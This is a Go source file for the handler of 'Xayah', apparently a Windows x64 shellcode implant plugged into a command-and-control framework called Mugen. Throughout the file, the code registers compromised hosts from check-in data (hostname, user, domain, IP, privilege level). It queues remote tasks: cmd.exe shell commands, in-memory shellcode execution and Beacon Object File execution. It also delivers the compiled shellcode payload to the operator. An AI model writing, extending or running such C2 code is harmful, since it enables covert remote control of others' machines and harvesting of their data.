package main

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"

	"xayah-handler/internal/logger"
	"xayah-handler/internal/mugen"
	"xayah-handler/internal/protocol"
)

// -------------------------------------------------------------------- //
// Constants                                                             //
// -------------------------------------------------------------------- //

const (
	xayahName    = "Xayah"
	xayahVersion = "1.0"
	xayahAuthor  = "Xayah"
	// MagicValue 'XAYA' = 0x58415941
	xayahMagicStr = "0x58415941"
)

// -------------------------------------------------------------------- //
// Agent definition                                                      //
// -------------------------------------------------------------------- //

// newXayahAgent builds the complete AgentDef for Mugen.
func newXayahAgent(svc *mugen.Client) *mugen.AgentDef {
	return &mugen.AgentDef{
		Name:        xayahName,
		Description: "Windows x64 shellcode agent: Xayah protocol",
		Version:     xayahVersion,
		Author:      xayahAuthor,
		MagicValue:  xayahMagicStr,
		Arch:        []string{"x64"},
		Formats: []mugen.AgentFormat{
			{Name: "Windows Shellcode", Extension: ".bin"},
		},
		BuildingConfig: map[string]any{
			"C2 Host":        "127.0.0.1",
			"C2 Port":        "8080",
			"Sleep (ms)":     "5000",
			"HTTPS":          false,
			"URI":            "/xayah",
			"shellcode_path": "",
		},
		Commands: xayahCommands(),
		Response: xayahResponse,
		Generate: xayahGenerate,
	}
}

// -------------------------------------------------------------------- //
// Commands                                                              //
// -------------------------------------------------------------------- //

func xayahCommands() []mugen.AgentCommand {
	return []mugen.AgentCommand{
		{
			CommandId:   int(protocol.CmdCheckin),
			Name:        "checkin",
			Description: "Request the agent to resend its metadata",
			NeedAdmin:   false,
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				pk := protocol.NewPacker(4)
				pk.AddU32LE(protocol.CmdCheckin)
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] checkin requested", id)
				}
				return pk.Bytes(), nil
			},
		},
		{
			CommandId:   int(protocol.CmdSleep),
			Name:        "sleep",
			Description: "Update the agent polling interval (ms)",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "ms", IsFilePath: false, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				msStr, ok := args["ms"].(string)
				if !ok {
					return nil, fmt.Errorf("sleep: missing ms parameter")
				}
				var ms uint32
				if _, err := fmt.Sscan(msStr, &ms); err != nil {
					return nil, fmt.Errorf("sleep: invalid ms value: %w", err)
				}
				if ms < 100 || ms > 3_600_000 {
					return nil, fmt.Errorf("sleep: ms out of range [100, 3600000]")
				}
				return protocol.BuildSleep(ms), nil
			},
		},
		{
			CommandId:   int(protocol.CmdShellEx),
			Name:        "shellex",
			Description: "Execute shellcode in-memory inside the current process",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "Shellcode Path", IsFilePath: true, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				val, ok := args["Shellcode Path"].(string)
				if !ok {
					return nil, fmt.Errorf("shellex: missing shellcode path")
				}
				sc, err := base64.StdEncoding.DecodeString(val)
				if err != nil {
					return nil, fmt.Errorf("shellex: base64 decode: %w", err)
				}
				if len(sc) == 0 {
					return nil, fmt.Errorf("shellex: empty shellcode")
				}
				if len(sc) > protocol.MaxMsgSize {
					return nil, fmt.Errorf("shellex: shellcode too large (%d bytes)", len(sc))
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] shellex: %d bytes", id, len(sc))
				}
				return protocol.BuildShellEx(sc), nil
			},
		},
		{
			CommandId:   int(protocol.CmdShell),
			Name:        "shell",
			Description: "Execute a shell command on the target (cmd.exe /c) and return output",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "cmd", IsFilePath: false, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				cmd, ok := args["cmd"].(string)
				if !ok || cmd == "" {
					return nil, fmt.Errorf("shell: missing cmd parameter")
				}
				if len(cmd) > 8192 {
					return nil, fmt.Errorf("shell: command too long (%d bytes)", len(cmd))
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] shell: %q", id, cmd)
				}
				return protocol.BuildShell(cmd), nil
			},
		},
		{
			CommandId:   int(protocol.CmdInlineExecute),
			Name:        "inline-execute",
			Description: "Execute a Beacon Object File (COFF/BOF) in the current process",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "Path", IsFilePath: true, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				obj, src, err := resolveObjectFile(args)
				if err != nil {
					return nil, fmt.Errorf("inline-execute: %w", err)
				}
				if len(obj) > protocol.MaxMsgSize {
					return nil, fmt.Errorf("inline-execute: object too large (%d bytes)", len(obj))
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] inline-execute: %d bytes (from %s)", id, len(obj), src)
				}
				return protocol.BuildInlineExecute(obj), nil
			},
		},
		{
			CommandId:   int(protocol.CmdExit),
			Name:        "exit",
			Description: "Cleanly terminate the agent",
			NeedAdmin:   false,
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				pk := protocol.NewPacker(4)
				pk.AddU32LE(protocol.CmdExit)
				return pk.Bytes(), nil
			},
		},
	}
}

// -------------------------------------------------------------------- //
// xayahResponse: handle HTTP packets from the agent                   //
// -------------------------------------------------------------------- //

func xayahResponse(svc *mugen.Client, body map[string]any) []byte {

	/*
	 * Mugen pre-parses the header before forwarding to us.
	 * body["AgentHeader"] already contains Size, MagicValue, AgentID (strings).
	 * body["Response"]    = base64([4B CmdID BE][...payload...])
	 *                       <- everything AFTER the first 12 bytes
	 */

	agentHeader, hasHeader := body["AgentHeader"]
	if !hasHeader {
		logger.Error("xayahResponse: missing AgentHeader")
		return nil
	}

	// ── Validate MagicValue from AgentHeader ─────────────────────────────
	headerMap, _ := agentHeader.(map[string]any)
	magicStr, _ := headerMap["MagicValue"].(string)
	magicVal, parseErr := strconv.ParseUint(strings.TrimPrefix(magicStr, "0x"), 16, 32)
	if parseErr != nil || uint32(magicVal) != protocol.MagicValue {
		logger.Error("xayahResponse: invalid magic %q (expected %08x)", magicStr, protocol.MagicValue)
		return nil
	}

	agentIDStr_hdr, _ := headerMap["AgentID"].(string)
	logger.Debug("xayahResponse: magic=0x%08x agentID_hdr=%s", magicVal, agentIDStr_hdr)

	// ── Decode body["Response"] ──────────────────────────────────────────
	rawB64, ok := body["Response"].(string)
	if !ok {
		logger.Error("xayahResponse: missing Response field")
		return nil
	}
	raw, err := base64.StdEncoding.DecodeString(rawB64)
	if err != nil {
		logger.Error("xayahResponse: base64 decode: %v", err)
		return nil
	}
	if len(raw) > protocol.MaxMsgSize {
		logger.Error("xayahResponse: packet too large (%d)", len(raw))
		return nil
	}

	logger.Debug("xayahResponse payload (%d bytes):\n%s", len(raw), hex.Dump(raw))

	// body["Response"] starts directly at CommandID (Mugen has already consumed
	// payload_size + MagicValue + AgentID from the raw HTTP body).
	p := protocol.NewParser(raw)
	if p.Remain() < 4 {
		logger.Error("xayahResponse: packet too short (%d bytes)", len(raw))
		return nil
	}

	// 1. CommandID: first field in Header.Data
	cmdID, err := p.ReadU32()
	if err != nil {
		logger.Error("xayahResponse: cmdID: %v", err)
		return nil
	}
	// p is now positioned at the command-specific payload

	agentInfo, agentPresent := body["Agent"].(map[string]any)
	if !agentPresent || agentInfo == nil {
		agentInfo = nil
	}
	agentIDStr, _ := agentInfo["NameID"].(string)

	logger.Debug("xayahResponse: cmdID=0x%x agentPresent=%v", cmdID, agentInfo != nil)

	// ================================================================ //
	// Agent not yet registered -> only CHECKIN accepted                 //
	// ================================================================ //
	if agentInfo == nil {
		if cmdID != protocol.CmdCheckin {
			logger.Error("xayahResponse: unregistered agent, cmd 0x%x rejected", cmdID)
			return nil
		}
		info, err := protocol.ParseCheckin(p)
		if err != nil {
			logger.Error("xayahResponse: parseCheckin: %v", err)
			return nil
		}
		logger.Info("[NEW AGENT] id=0x%08x host=%s user=%s domain=%s ip=%s proc=%s pid=%d arch=%s elevated=%v os=%s",
			info.AgentID, info.Hostname, info.Username, info.Domain,
			info.IPAddr, info.ProcessName(), info.PID,
			info.ProcessArch(), info.IsElevated(), info.OSVersion())

		/*
		 * Mugen expects "OS Version" as "major.minor.isServer.sp.build"
		 * (5 dot-separated integers) and "OS Build" as a separate string.
		 * See RegisterInfoToInstance -> getWindowsVersionString in agent.go.
		 */
		osVersionDot := fmt.Sprintf("%d.%d.%d.%d.%d",
			info.OSMajor, info.OSMinor, 0, 0, info.OSBuild)

		regInfo := map[string]any{
			"AgentID":          fmt.Sprintf("%08x", info.AgentID),
			"Hostname":         info.Hostname,
			"Username":         info.Username,
			"Domain":           info.Domain,
			"InternalIP":       info.IPAddr,
			"Process Path":     info.ProcPath,
			"Process Name":     info.ProcessName(),
			"Process ID":       fmt.Sprintf("%d", info.PID),
			"Process Arch":     info.ProcessArch(),
			"Process Elevated": fmt.Sprintf("%v", info.IsElevated()),
			"OS Version":       osVersionDot,
			"OS Build":         fmt.Sprintf("%d", info.OSBuild),
			"Sleep":            "5000",
		}
		if err := svc.RegisterAgent(agentHeader, regInfo); err != nil {
			logger.Error("xayahResponse: RegisterAgent: %v", err)
			return nil
		}

		// Response: AgentID in little-endian 4 bytes
		resp := make([]byte, 4)
		binary.LittleEndian.PutUint32(resp, info.AgentID)
		return resp
	}

	// ================================================================ //
	// Agent registered                                                  //
	// ================================================================ //

	switch cmdID {

	case protocol.CmdCheckin:
		info, err := protocol.ParseCheckin(p)
		if err != nil {
			logger.Error("[%s] re-checkin: %s", agentIDStr, err)
			return nil
		}
		out := fmt.Sprintf(
			"\nMeta Data:\n"+
				"  Agent ID    : %08x\n"+
				"  Hostname    : %s\n"+
				"  Username    : %s\n"+
				"  Domain      : %s\n"+
				"  IP          : %s\n"+
				"  Process     : %s (PID %d)\n"+
				"  Arch        : %s  Elevated : %v\n"+
				"  OS          : %s\n",
			info.AgentID, info.Hostname, info.Username, info.Domain,
			info.IPAddr, info.ProcessName(), info.PID,
			info.ProcessArch(), info.IsElevated(), info.OSVersion(),
		)
		_ = svc.ConsoleWrite(agentIDStr, mugen.MsgInfo, "checkin info:", out)

	case protocol.CmdOutput:
		out, err := protocol.ParseOutput(p)
		if err != nil {
			logger.Error("[%s] output: %s", agentIDStr, err)
			return nil
		}
		msgType := mugen.MsgGood
		switch out.Type {
		case protocol.CbError:
			msgType = mugen.MsgError
		case protocol.CbInfo:
			msgType = mugen.MsgInfo
		}
		_ = svc.ConsoleWrite(agentIDStr, msgType, "output:", out.Text)

	case protocol.CmdTaskGet:
		tasks, err := svc.GetTaskQueue(agentInfo)
		if err != nil {
			logger.Error("[%s] getTaskQueue: %s", agentIDStr, err)
			return protocol.BuildNop()
		}
		if len(tasks) == 0 {
			logger.Debug("[%s] empty queue -> NOP", agentIDStr)
			return protocol.BuildNop()
		}
		logger.Info("[%s] sending tasks (%d bytes)", agentIDStr, len(tasks))
		return tasks

	default:
		logger.Error("[%s] unknown cmdID 0x%x: ignored", agentIDStr, cmdID)
	}

	return nil
}

// -------------------------------------------------------------------- //
// xayahGenerate: send compiled shellcode to the operator              //
// -------------------------------------------------------------------- //

func xayahGenerate(svc *mugen.Client, body map[string]any) {
	clientID, _ := body["ClientID"].(string)
	if clientID == "" {
		logger.Error("xayahGenerate: missing ClientID")
		return
	}

	config, _ := body["BuildConfig"].(map[string]any)
	binPath := resolveBinPath(config)

	_ = svc.BuilderLog(clientID, mugen.MsgInfo, "Loading shellcode: "+binPath)

	shellcode, err := os.ReadFile(binPath)
	if err != nil {
		msg := fmt.Sprintf("Could not read shellcode: %v", err)
		logger.Error("xayahGenerate: %s", msg)
		_ = svc.BuilderLog(clientID, mugen.MsgError, msg)
		return
	}
	if len(shellcode) == 0 {
		_ = svc.BuilderLog(clientID, mugen.MsgError, "Empty shellcode")
		return
	}

	_ = svc.BuilderLog(clientID, mugen.MsgGood,
		fmt.Sprintf("Shellcode ready: %d bytes", len(shellcode)))

	if err := svc.BuilderPayload(clientID, "Xayah.x64.bin", shellcode); err != nil {
		logger.Error("xayahGenerate: BuilderPayload: %v", err)
	}
}

// resolveObjectFile loads a BOF/COFF from Mugen args.
// Accepts either:
//   - base64 file contents (GUI file picker with IsFilePath)
//   - absolute/relative filesystem path (CLI: inline-execute /path/to/file.o)
func resolveObjectFile(args map[string]any) (data []byte, source string, err error) {
	keys := []string{"Path", "path", "BOF Path", "Object Path", "File", "file"}
	var val string
	var usedKey string

	for _, k := range keys {
		if v, ok := args[k].(string); ok && strings.TrimSpace(v) != "" {
			val = v
			usedKey = k
			break
		}
	}

	// Fallback: any string arg that looks like a .o/.obj path
	if val == "" {
		for k, raw := range args {
			if k == "Command" || k == "DemonID" || k == "AgentID" {
				continue
			}
			s, ok := raw.(string)
			if !ok || s == "" {
				continue
			}
			low := strings.ToLower(s)
			if strings.HasSuffix(low, ".o") || strings.HasSuffix(low, ".obj") ||
				strings.Contains(s, "/") || strings.Contains(s, "\\") {
				val = s
				usedKey = k
				break
			}
		}
	}

	if val == "" {
		argKeys := make([]string, 0, len(args))
		for k := range args {
			argKeys = append(argKeys, k)
		}
		return nil, "", fmt.Errorf("missing Path (args keys: %v)", argKeys)
	}

	// 1) GUI path: value is base64 of file bytes
	if decoded, decErr := base64.StdEncoding.DecodeString(val); decErr == nil && len(decoded) > 0 {
		// COFF x64 machine type 0x8664, or at least non-trivial binary
		if len(decoded) >= 2 {
			magic := binary.LittleEndian.Uint16(decoded[:2])
			if magic == 0x8664 || magic == 0x14c {
				return decoded, "base64:"+usedKey, nil
			}
		}
		// If it does not look like a filesystem path, accept raw decode
		if !strings.Contains(val, "/") && !strings.Contains(val, "\\") && !strings.Contains(val, ".") {
			return decoded, "base64:"+usedKey, nil
		}
	}

	// 2) CLI path: value is a path on the handler/operator machine
	path := val
	if decoded, decErr := base64.StdEncoding.DecodeString(val); decErr == nil {
		// Sometimes the path string itself is base64-encoded
		if p := string(decoded); strings.Contains(p, "/") || strings.Contains(p, "\\") ||
			strings.HasSuffix(strings.ToLower(p), ".o") {
			path = p
		}
	}

	data, readErr := os.ReadFile(path)
	if readErr != nil {
		return nil, "", fmt.Errorf("read %q: %w (key=%s)", path, readErr, usedKey)
	}
	if len(data) == 0 {
		return nil, "", fmt.Errorf("empty file %q", path)
	}
	return data, "file:"+path, nil
}

// resolveBinPath locates the compiled shellcode binary.
func resolveBinPath(config map[string]any) string {
	if config != nil {
		if p, ok := config["shellcode_path"].(string); ok && p != "" {
			return p
		}
	}
	exe, _ := os.Executable()
	base := filepath.Dir(exe)

	// Absolute path of the current working directory (e.g. go run ./cmd)
	cwd, _ := os.Getwd()

	candidates := []string{
		// From the current directory (e.g. launched from handler/) -> ../agent/Bin/
		filepath.Join(cwd, "..", "agent", "Bin", "Xayah.x64.bin"),
		// From the current directory (e.g. launched from Xayah/) -> agent/Bin/
		filepath.Join(cwd, "agent", "Bin", "Xayah.x64.bin"),
		// From the compiled executable directory
		filepath.Join(base, "..", "agent", "Bin", "Xayah.x64.bin"),
		filepath.Join(base, "agent", "Bin", "Xayah.x64.bin"),
	}
	for _, c := range candidates {
		if _, err := os.Stat(c); err == nil {
			return c
		}
	}
	return candidates[len(candidates)-1]
}

// processName extracts the executable name from a Windows path.
func processName(path string) string {
	path = strings.ReplaceAll(path, "\\", "/")
	parts := strings.Split(path, "/")
	return parts[len(parts)-1]
}
